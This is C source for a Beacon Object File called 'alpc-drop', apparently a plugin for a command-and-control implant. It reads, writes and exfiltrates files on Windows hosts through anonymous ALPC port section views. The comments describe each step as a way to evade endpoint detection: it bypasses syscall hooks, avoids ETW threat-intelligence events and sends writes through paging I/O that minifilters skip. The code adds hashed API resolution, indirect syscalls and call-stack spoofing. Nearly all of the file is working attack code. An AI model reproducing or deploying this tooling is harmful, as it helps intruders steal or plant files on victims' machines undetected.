/*
 * alpc-drop -- File transfer via anonymous ALPC port section view mapping.
 *
 * Novel primitive chain (3 undocumented behaviors):
 *
 *   (1) Anonymous ALPC port: NtAlpcCreatePort with NULL ObjectAttributes
 *       creates a port with zero Object Manager namespace presence -- no
 *       \RPC Control\ entry, no named object for handle enumeration tools.
 *
 *   (2) ALPC port section + section view: NtAlpcCreatePortSection registers
 *       a file-backed section with the anonymous port, then
 *       NtAlpcCreateSectionView maps the file contents via the kernel-
 *       internal AlpcpCreateView -> MiMapViewOfSection path.  This mapping
 *       bypasses user-mode NtMapViewOfSection syscall hooks entirely.
 *
 *   (3) The ALPC internal mapping path generates ZERO ETW-TI events:
 *       no EtwTiLogMapExecView, no EtwTiLogReadWriteVm.  Read access uses
 *       page faults (paging I/O) only -- no IRP_MJ_READ from user mode.
 *       Write access flushes via NtFlushVirtualMemory (paging I/O with
 *       IRP_PAGING_IO | IRP_NOCACHE), which most EDR minifilters skip.
 *
 * Args:
 *   1. short:    mode (0=read, 1=write, 2=download)
 *   2. z-string: file path
 *   3. b-binary: payload data (write mode only)
 *
 * x64 only.
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "common/beacon.h"

/* Pull NTSTATUS definition. */
#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * NT structures (defined here to avoid winternl.h dependency)
 * ====================================================================== */

typedef struct {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} BOF_USTR;

typedef struct {
    ULONG     Length;
    HANDLE    RootDirectory;
    BOF_USTR *ObjectName;
    ULONG     Attributes;
    PVOID     SecurityDescriptor;
    PVOID     SecurityQualityOfService;
} BOF_OA;

typedef struct {
    union {
        NTSTATUS  Status;
        PVOID     Pointer;
    };
    ULONG_PTR Information;
} BOF_IOSB;

typedef struct {
    LARGE_INTEGER AllocationSize;
    LARGE_INTEGER EndOfFile;
    ULONG         NumberOfLinks;
    BOOLEAN       DeletePending;
    BOOLEAN       Directory;
} BOF_STD_INFO;

typedef struct {
    LARGE_INTEGER EndOfFile;
} BOF_EOF_INFO;

/* ======================================================================
 * ALPC structures (layout verified against ntdll 26300 / phnt)
 *
 * BOF_SQOS:  SECURITY_QUALITY_OF_SERVICE equivalent (12 bytes).
 *
 * BOF_ALPC_PORT_ATTR (0x48 bytes on x64):
 *   0x00  ULONG Flags
 *   0x04  BOF_SQOS SecurityQos   (12 bytes)
 *   0x10  SIZE_T MaxMessageLength
 *   0x18  SIZE_T MemoryBandwidth
 *   0x20  SIZE_T MaxPoolUsage
 *   0x28  SIZE_T MaxSectionSize
 *   0x30  SIZE_T MaxViewSize
 *   0x38  SIZE_T MaxTotalSectionSize
 *   0x40  ULONG DupObjectTypes
 *   0x44  ULONG Reserved (x64 padding)
 *
 * BOF_ALPC_VIEW_ATTR (0x20 bytes on x64):
 *   0x00  ULONG Flags
 *   0x04  ULONG Reserved
 *   0x08  PVOID SectionHandle   (ALPC internal handle, NOT NT handle)
 *   0x10  PVOID ViewBase        (NULL on input -> kernel chooses)
 *   0x18  SIZE_T ViewSize
 * ====================================================================== */

typedef struct {
    ULONG Length;              /* sizeof(SECURITY_QUALITY_OF_SERVICE) = 12 */
    ULONG ImpersonationLevel;  /* SECURITY_IMPERSONATION_LEVEL enum       */
    UCHAR ContextTrackingMode; /* BOOLEAN                                 */
    UCHAR EffectiveOnly;       /* BOOLEAN                                 */
} BOF_SQOS;

typedef struct {
    ULONG     Flags;
    BOF_SQOS  SecurityQos;
    SIZE_T    MaxMessageLength;
    SIZE_T    MemoryBandwidth;
    SIZE_T    MaxPoolUsage;
    SIZE_T    MaxSectionSize;
    SIZE_T    MaxViewSize;
    SIZE_T    MaxTotalSectionSize;
    ULONG     DupObjectTypes;
#ifdef _WIN64
    ULONG     Reserved;
#endif
} BOF_ALPC_PORT_ATTR;

typedef struct {
    ULONG  Flags;
    ULONG  Reserved;
    PVOID  SectionHandle;   /* ALPC_HANDLE from NtAlpcCreatePortSection */
    PVOID  ViewBase;
    SIZE_T ViewSize;
} BOF_ALPC_VIEW_ATTR;

/* ======================================================================
 * Constants
 * ====================================================================== */

#define BOF_OBJ_CI              0x00000040u   /* OBJ_CASE_INSENSITIVE     */
#define BOF_FILE_OPEN           1u
#define BOF_FILE_OVERWRITE_IF   5u
#define BOF_FILE_SYNC_NONALERT  0x00000020u   /* FILE_SYNCHRONOUS_IO_NONALERT */
#define BOF_FILE_NON_DIR        0x00000040u   /* FILE_NON_DIRECTORY_FILE  */
#define BOF_FILE_STD_INFO_CLS   5u            /* FileStandardInformation  */
#define BOF_FILE_EOF_INFO_CLS   20u           /* FileEndOfFileInformation */
#define BOF_SQOS_LENGTH         12u           /* sizeof(SQOS)             */
#define BOF_SEC_IMPERSONATION   2u            /* SecurityImpersonation    */
#define BOF_MIN_MSG_LEN         0x148u        /* PORT_MESSAGE + inline    */
#define BOF_REGION_GRAN         0x10000u      /* AlpcpRegionGranularity   */

#ifndef SEC_COMMIT
#define SEC_COMMIT              0x08000000u
#endif

#ifndef SECTION_MAP_READ
#define SECTION_MAP_READ        0x0004u
#endif
#ifndef SECTION_MAP_WRITE
#define SECTION_MAP_WRITE       0x0002u
#endif

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "common/resolve.h"
#include "common/spoof.h"
#include "common/syscall.h"

/* ======================================================================
 * DJB2 hash constants (APIs not already in resolve.h)
 * ====================================================================== */

/* File APIs */
#define H_NtOpenFile             0xc29c5019u
#define H_NtCreateFile           0x15a5ecdbu
#define H_NtQueryInformationFile 0x4725f863u
#define H_NtSetInformationFile   0x6e88b479u
#define H_NtFlushVirtualMemory   0xf6571d09u

/* ALPC APIs -- SSN-resolved via Hell's Hall like all other NT functions.
 * These are exported from ntdll on all Win10/11 builds (confirmed 26300). */
#define H_NtAlpcCreatePort          0x5bf48560u
#define H_NtAlpcCreatePortSection   0x95b856b5u
#define H_NtAlpcCreateSectionView   0xdfa593ebu
#define H_NtAlpcDeleteSectionView   0x37c1704au
#define H_NtAlpcDeletePortSection   0xedd43314u

/* ======================================================================
 * NtCreateFile has 11 parameters -- exceeds SCALL10 spoof limit.
 * Dispatch through sc_stub (indirect syscall) without the return-address
 * spoof trampoline.  NtCreateFile fires IRP_MJ_CREATE which is unavoidable
 * and benign, so the absence of return-address spoofing on this single
 * call is acceptable.
 * ====================================================================== */

#if defined(_WIN64) && !defined(TEST)

#undef ISYSCALL11
#define ISYSCALL11(e, a1,a2,a3,a4,a5,a6,a7,a8,a9,a10,a11) \
    (sc_prepare(e), ((NTSTATUS (*)(ULONG_PTR,ULONG_PTR,ULONG_PTR,ULONG_PTR, \
        ULONG_PTR,ULONG_PTR,ULONG_PTR,ULONG_PTR,ULONG_PTR,ULONG_PTR, \
        ULONG_PTR))sc_stub)( \
        (ULONG_PTR)(a1),(ULONG_PTR)(a2),(ULONG_PTR)(a3),(ULONG_PTR)(a4), \
        (ULONG_PTR)(a5),(ULONG_PTR)(a6),(ULONG_PTR)(a7),(ULONG_PTR)(a8), \
        (ULONG_PTR)(a9),(ULONG_PTR)(a10),(ULONG_PTR)(a11)))

#else  /* TEST or x86 -- direct call to resolved function address */

typedef NTSTATUS (NTAPI *FN_SC_11)(
    ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR,
    ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR,
    ULONG_PTR);

#undef ISYSCALL11
#define ISYSCALL11(e, a1,a2,a3,a4,a5,a6,a7,a8,a9,a10,a11) \
    ((FN_SC_11)((e)->fn_addr))( \
        (ULONG_PTR)(a1),(ULONG_PTR)(a2),(ULONG_PTR)(a3),(ULONG_PTR)(a4), \
        (ULONG_PTR)(a5),(ULONG_PTR)(a6),(ULONG_PTR)(a7),(ULONG_PTR)(a8), \
        (ULONG_PTR)(a9),(ULONG_PTR)(a10),(ULONG_PTR)(a11))

#endif

/* Non-zero init -- stability.  Volatile for cli4bofs EAX zeroing. */
static volatile int g_init = 1;

/* ======================================================================
 * Helpers (no CRT dependency)
 * ====================================================================== */

/* Byte-by-byte copy -- prevents compiler from emitting memcpy call. */
static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

/* Byte-by-byte zero fill. */
static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/* Build NT object path (\??\<dos_path>) from operator-supplied DOS path. */
static int build_nt_path(const char *dos, int dosLen,
                         wchar_t *buf, int bufMax,
                         BOF_USTR *us)
{
    int i, pos = 0;
    if (bufMax < 6) return 0;
    buf[pos++] = L'\\';
    buf[pos++] = L'?';
    buf[pos++] = L'?';
    buf[pos++] = L'\\';
    for (i = 0; i < dosLen && dos[i] && pos < bufMax - 1; i++)
        buf[pos++] = (wchar_t)(unsigned char)dos[i];
    buf[pos] = L'\0';
    us->Length        = (USHORT)(pos * sizeof(wchar_t));
    us->MaximumLength = us->Length + sizeof(wchar_t);
    us->Buffer        = buf;
    return 1;
}

/* Extract filename from path (last component after \ or /). */
static const char *extract_fname(const char *path, int pathLen)
{
    int i;
    const char *last = path;
    for (i = 0; i < pathLen && path[i]; i++) {
        if (path[i] == '\\' || path[i] == '/')
            last = path + i + 1;
    }
    return last;
}

/* Round up to ALPC region granularity (64 KB). */
static SIZE_T alpc_align(LONGLONG sz)
{
    SIZE_T v = (SIZE_T)sz;
    return (v + BOF_REGION_GRAN - 1) & ~(SIZE_T)(BOF_REGION_GRAN - 1);
}

/* ======================================================================
 * init_alpc_port_attr -- populate ALPC port attributes for given data size.
 *
 * Anonymous port: no flags, SecurityQos at SecurityImpersonation,
 * MaxSectionSize/MaxViewSize/MaxTotalSectionSize set to accomodate
 * the target file data (rounded up to 64 KB ALPC region granularity).
 * ====================================================================== */

static void init_alpc_port_attr(BOF_ALPC_PORT_ATTR *pa, SIZE_T dataSz)
{
    SIZE_T aligned = alpc_align((LONGLONG)dataSz);
    if (aligned == 0) aligned = BOF_REGION_GRAN;

    bof_zero((volatile BYTE *)pa, sizeof(*pa));
    pa->SecurityQos.Length             = BOF_SQOS_LENGTH;
    pa->SecurityQos.ImpersonationLevel = BOF_SEC_IMPERSONATION;
    pa->MaxMessageLength    = BOF_MIN_MSG_LEN;
    pa->MaxSectionSize      = aligned;
    pa->MaxViewSize         = aligned;
    pa->MaxTotalSectionSize = aligned;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
    /* ---- Null-args guard (non-negotiable per CLAUDE.md) ---- */
    if (!args || len < 6) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0;
        return;
    }

#ifndef _WIN64
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    {
    /* ---- Local variables (all at top for C89 + goto compat) ---- */
    datap       parser;
    short       mode;           /* 0=read, 1=write, 2=download         */
    char       *path     = NULL;
    int         pathLen  = 0;
    char       *wdata    = NULL; /* write payload (mode 1 only)        */
    int         wdataLen = 0;

    PVOID       ntdll    = NULL;

    /* Syscall entries -- file ops */
    SC_ENTRY    sc_of;          /* NtOpenFile                          */
    SC_ENTRY    sc_cf;          /* NtCreateFile                        */
    SC_ENTRY    sc_cs;          /* NtCreateSection                     */
    SC_ENTRY    sc_qi;          /* NtQueryInformationFile              */
    SC_ENTRY    sc_si;          /* NtSetInformationFile                */
    SC_ENTRY    sc_fv;          /* NtFlushVirtualMemory                */
    SC_ENTRY    sc_cl;          /* NtClose                             */

    /* Syscall entries -- ALPC ops */
    SC_ENTRY    sc_acp;         /* NtAlpcCreatePort                    */
    SC_ENTRY    sc_acps;        /* NtAlpcCreatePortSection             */
    SC_ENTRY    sc_acsv;        /* NtAlpcCreateSectionView             */
    SC_ENTRY    sc_adsv;        /* NtAlpcDeleteSectionView             */
    SC_ENTRY    sc_adps;        /* NtAlpcDeletePortSection             */

    /* Handles + state */
    HANDLE      hFile     = NULL;
    HANDLE      hSec      = NULL;
    HANDLE      hPort     = NULL;
    PVOID       alpcSec   = NULL;  /* ALPC internal section handle     */
    SIZE_T      actSecSz  = 0;     /* actual section size (rounded)    */
    NTSTATUS    st;

    BOF_ALPC_PORT_ATTR   portAttr;
    BOF_ALPC_VIEW_ATTR   viewAttr;

    wchar_t     ntPath[520];
    BOF_USTR    us;
    BOF_OA      oa;
    BOF_IOSB    iosb;
    LONGLONG    fileSize = 0;

    /* Zero viewAttr early for cleanup safety. */
    bof_zero((volatile BYTE *)&viewAttr, sizeof(viewAttr));

    /* ---- Parse operator arguments ---------------------------------- */
    BeaconDataParse(&parser, args, len);
    mode = BeaconDataShort(&parser);
    path = BeaconDataExtract(&parser, &pathLen);

    if (!path || pathLen <= 1) {
        BeaconPrintf(CALLBACK_ERROR, "no path");
        g_init = 0; return;
    }

    if (mode == 1) {
        wdata = BeaconDataExtract(&parser, &wdataLen);
        if (!wdata || wdataLen <= 0) {
            BeaconPrintf(CALLBACK_ERROR, "no data");
            g_init = 0; return;
        }
    }

    if (mode < 0 || mode > 2) {
        BeaconPrintf(CALLBACK_ERROR, "bad mode");
        g_init = 0; return;
    }

    /* ---- Module resolution (PEB walk, zero strings) ---------------- */
    ntdll = resolve_module(H_NTDLL_DLL);
    if (!ntdll) {
        BeaconPrintf(CALLBACK_ERROR, "resolve failed");
        g_init = 0; return;
    }

    /* ---- NT API resolution (SSN + function address) ---------------- */
    if (!sc_resolve(ntdll, H_NtOpenFile,                &sc_of)  ||
        !sc_resolve(ntdll, H_NtCreateFile,              &sc_cf)  ||
        !sc_resolve(ntdll, H_NtCreateSection,           &sc_cs)  ||
        !sc_resolve(ntdll, H_NtQueryInformationFile,    &sc_qi)  ||
        !sc_resolve(ntdll, H_NtSetInformationFile,      &sc_si)  ||
        !sc_resolve(ntdll, H_NtFlushVirtualMemory,      &sc_fv)  ||
        !sc_resolve(ntdll, H_NtClose,                   &sc_cl)  ||
        !sc_resolve(ntdll, H_NtAlpcCreatePort,          &sc_acp) ||
        !sc_resolve(ntdll, H_NtAlpcCreatePortSection,   &sc_acps)||
        !sc_resolve(ntdll, H_NtAlpcCreateSectionView,   &sc_acsv)||
        !sc_resolve(ntdll, H_NtAlpcDeleteSectionView,   &sc_adsv)||
        !sc_resolve(ntdll, H_NtAlpcDeletePortSection,   &sc_adps)) {
        BeaconPrintf(CALLBACK_ERROR, "NT resolve failed");
        g_init = 0; return;
    }

    /* ---- Indirect syscall gadget + return-address spoof ------------ */
    if (!sc_init_gadget(ntdll)) {
        BeaconPrintf(CALLBACK_ERROR, "gadget failed");
        g_init = 0; return;
    }
    init_spoof(sc_cl.fn_addr);

    /* ---- Build NT object path (\??\<dos_path>) --------------------- */
    if (!build_nt_path(path, pathLen, ntPath,
                       (int)(sizeof(ntPath) / sizeof(ntPath[0])), &us)) {
        BeaconPrintf(CALLBACK_ERROR, "path failed");
        g_init = 0; return;
    }

    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length      = sizeof(oa);
    oa.ObjectName  = &us;
    oa.Attributes  = BOF_OBJ_CI;

    /* ================================================================
     * WRITE PATH (mode == 1)
     *
     * NtCreateFile -> NtSetInformationFile(EOF) -> NtCreateSection(RW)
     * -> NtAlpcCreatePort (anonymous) -> NtAlpcCreatePortSection
     * -> NtAlpcCreateSectionView -> memcpy -> NtFlushVirtualMemory
     * -> cleanup.
     *
     * IRP_MJ_CREATE fires (unavoidable, benign).
     * Data write goes through paging I/O flush -- most EDR minifilters
     * skip IRP_PAGING_IO for performance.
     * No NtMapViewOfSection syscall -- ALPC kernel-internal path.
     * No ETW-TI events on the mapping or view creation path.
     * ================================================================ */
    if (mode == 1) {
        LARGE_INTEGER secSz;

        /* Step 1: Create/overwrite target file. */
        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        st = ISYSCALL11(&sc_cf,
            &hFile,
            GENERIC_READ | GENERIC_WRITE | SYNCHRONIZE,
            &oa,
            &iosb,
            NULL,                               /* AllocationSize      */
            FILE_ATTRIBUTE_NORMAL,
            0,                                  /* ShareAccess (excl.) */
            BOF_FILE_OVERWRITE_IF,
            BOF_FILE_SYNC_NONALERT | BOF_FILE_NON_DIR,
            NULL,                               /* EaBuffer            */
            0);                                 /* EaLength            */
        if (st < 0) {
            BeaconPrintf(CALLBACK_ERROR, "e1: 0x%08lx", (unsigned long)st);
            g_init = 0; return;
        }

        /* Step 2: Set file size for section creation. */
        {
            BOF_EOF_INFO eof;
            eof.EndOfFile.QuadPart = (LONGLONG)wdataLen;
            bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
            st = ISYSCALL5(&sc_si,
                hFile, &iosb, &eof, sizeof(eof), BOF_FILE_EOF_INFO_CLS);
            if (st < 0) {
                BeaconPrintf(CALLBACK_ERROR, "e2: 0x%08lx", (unsigned long)st);
                goto cleanup;
            }
        }

        /* Step 3: File-backed section (PAGE_READWRITE). */
        secSz.QuadPart = (LONGLONG)wdataLen;
        st = ISYSCALL7(&sc_cs,
            &hSec,
            SECTION_MAP_READ | SECTION_MAP_WRITE,
            NULL,                               /* ObjectAttributes    */
            &secSz,
            PAGE_READWRITE,
            SEC_COMMIT,
            hFile);
        if (st < 0) {
            BeaconPrintf(CALLBACK_ERROR, "e3: 0x%08lx", (unsigned long)st);
            goto cleanup;
        }

        /* Step 4: Anonymous ALPC port (NULL ObjectAttributes). */
        init_alpc_port_attr(&portAttr, (SIZE_T)wdataLen);
        st = ISYSCALL3(&sc_acp, &hPort, NULL, &portAttr);
        if (st < 0) {
            BeaconPrintf(CALLBACK_ERROR, "e4: 0x%08lx", (unsigned long)st);
            goto cleanup;
        }

        /* Step 5: Register section as ALPC port section.
         * alpcSec receives the ALPC-internal section handle (not NT handle).
         * actSecSz receives the actual size (rounded to region granularity). */
        st = ISYSCALL6(&sc_acps,
            hPort, 0, hSec, (SIZE_T)wdataLen, &alpcSec, &actSecSz);
        if (st < 0) {
            BeaconPrintf(CALLBACK_ERROR, "e5: 0x%08lx", (unsigned long)st);
            goto cleanup;
        }

        /* Step 6: Create ALPC section view.
         * Kernel path: AlpcpCreateView -> MiMapViewOfSection (internal).
         * No user-mode NtMapViewOfSection syscall.
         * No EtwTiLogMapExecView.  No EtwTiLogReadWriteVm. */
        bof_zero((volatile BYTE *)&viewAttr, sizeof(viewAttr));
        viewAttr.SectionHandle = alpcSec;
        viewAttr.ViewSize      = actSecSz;

        st = ISYSCALL3(&sc_acsv, hPort, 0, &viewAttr);
        if (st < 0) {
            BeaconPrintf(CALLBACK_ERROR, "e6: 0x%08lx", (unsigned long)st);
            goto cleanup;
        }

        /* Step 7: Write payload to mapped view (pure memory op, zero IRPs). */
        bof_cpy((volatile BYTE *)viewAttr.ViewBase,
                (const BYTE *)wdata, (SIZE_T)wdataLen);

        /* Step 8: Flush dirty pages -- paging I/O bypasses minifilters.
         * Generates IRP_MJ_WRITE with IRP_PAGING_IO | IRP_SYNCHRONOUS_PAGING_IO
         * | IRP_NOCACHE flags. */
        {
            PVOID   fBase = viewAttr.ViewBase;
            SIZE_T  fSize = (SIZE_T)wdataLen;
            bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
            st = ISYSCALL4(&sc_fv,
                (HANDLE)(LONG_PTR)-1,           /* NtCurrentProcess    */
                &fBase, &fSize, &iosb);
            if (st < 0) {
                BeaconPrintf(CALLBACK_ERROR, "e7: 0x%08lx", (unsigned long)st);
                /* Fall through to cleanup even on flush failure. */
                goto cleanup_view;
            }
        }

        /* Success -- ordered cleanup and report. */
    cleanup_view:
        ISYSCALL3(&sc_adsv, hPort, 0, viewAttr.ViewBase);
        viewAttr.ViewBase = NULL;
        ISYSCALL3(&sc_adps, hPort, 0, alpcSec);
        alpcSec = NULL;
        ISYSCALL1(&sc_cl, hSec);  hSec  = NULL;
        ISYSCALL1(&sc_cl, hPort); hPort = NULL;
        ISYSCALL1(&sc_cl, hFile); hFile = NULL;

        if (st >= 0)
            BeaconPrintf(CALLBACK_OUTPUT, "W %d", wdataLen);
        g_init = 0;
        return;
    }

    /* ================================================================
     * READ PATH (mode == 0 or mode == 2)
     *
     * NtOpenFile -> NtQueryInformationFile -> NtCreateSection(RO)
     * -> NtAlpcCreatePort (anonymous) -> NtAlpcCreatePortSection
     * -> NtAlpcCreateSectionView -> BeaconOutput
     * -> cleanup.
     *
     * IRP_MJ_CREATE fires (unavoidable, benign).
     * Zero IRP_MJ_READ from user mode: data accessed via page faults
     * handled entirely by the Memory Manager (MmAccessFault -> IoPageRead
     * internally as paging I/O, invisible to most EDR minifilters).
     * No NtMapViewOfSection syscall.
     * No ETW-TI events.
     * ================================================================ */

    /* Step 1: Open file (read-only, shared read). */
    bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
    st = ISYSCALL6(&sc_of,
        &hFile,
        GENERIC_READ | SYNCHRONIZE,
        &oa,
        &iosb,
        FILE_SHARE_READ,
        BOF_FILE_SYNC_NONALERT | BOF_FILE_NON_DIR);
    if (st < 0) {
        BeaconPrintf(CALLBACK_ERROR, "e1: 0x%08lx", (unsigned long)st);
        g_init = 0; return;
    }

    /* Step 2: Query file size (FileStandardInformation). */
    {
        BOF_STD_INFO fsi;
        bof_zero((volatile BYTE *)&fsi, sizeof(fsi));
        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        st = ISYSCALL5(&sc_qi,
            hFile, &iosb, &fsi, sizeof(fsi), BOF_FILE_STD_INFO_CLS);
        if (st < 0) {
            BeaconPrintf(CALLBACK_ERROR, "e2: 0x%08lx", (unsigned long)st);
            goto cleanup;
        }
        fileSize = fsi.EndOfFile.QuadPart;
    }

    /* Handle empty file gracefully. */
    if (fileSize == 0) {
        ISYSCALL1(&sc_cl, hFile); hFile = NULL;
        BeaconPrintf(CALLBACK_OUTPUT, "R 0");
        g_init = 0; return;
    }

    /* BeaconOutput / BeaconDownload takes int / unsigned int length. */
    if (fileSize > 0x7FFFFFFFL) {
        BeaconPrintf(CALLBACK_ERROR, "too large");
        goto cleanup;
    }

    /* Step 3: File-backed section (PAGE_READONLY). */
    st = ISYSCALL7(&sc_cs,
        &hSec,
        SECTION_MAP_READ,
        NULL,                               /* ObjectAttributes    */
        NULL,                               /* MaxSize from file   */
        PAGE_READONLY,
        SEC_COMMIT,
        hFile);
    if (st < 0) {
        BeaconPrintf(CALLBACK_ERROR, "e3: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* Step 4: Anonymous ALPC port (NULL ObjectAttributes). */
    init_alpc_port_attr(&portAttr, (SIZE_T)fileSize);
    st = ISYSCALL3(&sc_acp, &hPort, NULL, &portAttr);
    if (st < 0) {
        BeaconPrintf(CALLBACK_ERROR, "e4: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* Step 5: Register section as ALPC port section. */
    st = ISYSCALL6(&sc_acps,
        hPort, 0, hSec, (SIZE_T)fileSize, &alpcSec, &actSecSz);
    if (st < 0) {
        BeaconPrintf(CALLBACK_ERROR, "e5: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* Step 6: Create ALPC section view.
     * Kernel-internal mapping: AlpcpCreateView -> MiMapViewOfSection.
     * Zero ETW-TI events.  Zero NtMapViewOfSection syscall. */
    bof_zero((volatile BYTE *)&viewAttr, sizeof(viewAttr));
    viewAttr.SectionHandle = alpcSec;
    viewAttr.ViewSize      = actSecSz;

    st = ISYSCALL3(&sc_acsv, hPort, 0, &viewAttr);
    if (st < 0) {
        BeaconPrintf(CALLBACK_ERROR, "e6: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* Step 7: Output file data.
     * Accessing viewAttr.ViewBase triggers page faults handled by the
     * Memory Manager as paging I/O -- no IRP_MJ_READ from user mode. */
    if (mode == 2) {
        /* Download mode -- output filename header + raw data.
         * BeaconDownload is not available on all loaders (cli4bofs lacks it),
         * so we emit the filename as a separate line and the raw data via
         * BeaconOutput, which every loader supports. */
        const char *fname = extract_fname(path, pathLen);
        BeaconPrintf(CALLBACK_OUTPUT, "DL %s %lld", fname, fileSize);
        BeaconOutput(CALLBACK_OUTPUT,
                     (const char *)viewAttr.ViewBase,
                     (int)fileSize);
    } else {
        /* Read mode -- output raw content. */
        BeaconOutput(CALLBACK_OUTPUT,
                     (const char *)viewAttr.ViewBase,
                     (int)fileSize);
    }

    /* Ordered cleanup: view -> port section -> section -> port -> file. */
    ISYSCALL3(&sc_adsv, hPort, 0, viewAttr.ViewBase);
    viewAttr.ViewBase = NULL;
    ISYSCALL3(&sc_adps, hPort, 0, alpcSec);
    alpcSec = NULL;
    ISYSCALL1(&sc_cl, hSec);  hSec  = NULL;
    ISYSCALL1(&sc_cl, hPort); hPort = NULL;
    ISYSCALL1(&sc_cl, hFile); hFile = NULL;
    BeaconPrintf(CALLBACK_OUTPUT, "R %lld", fileSize);
    g_init = 0;
    return;

    /* ---- Shared error cleanup -------------------------------------- */
cleanup:
    if (viewAttr.ViewBase && hPort)
        ISYSCALL3(&sc_adsv, hPort, 0, viewAttr.ViewBase);
    if (alpcSec && hPort)
        ISYSCALL3(&sc_adps, hPort, 0, alpcSec);
    if (hSec)  ISYSCALL1(&sc_cl, hSec);
    if (hPort) ISYSCALL1(&sc_cl, hPort);
    if (hFile) ISYSCALL1(&sc_cl, hFile);
    g_init = 0;

    } /* end of _WIN64 block scope */
#endif /* _WIN64 */
}
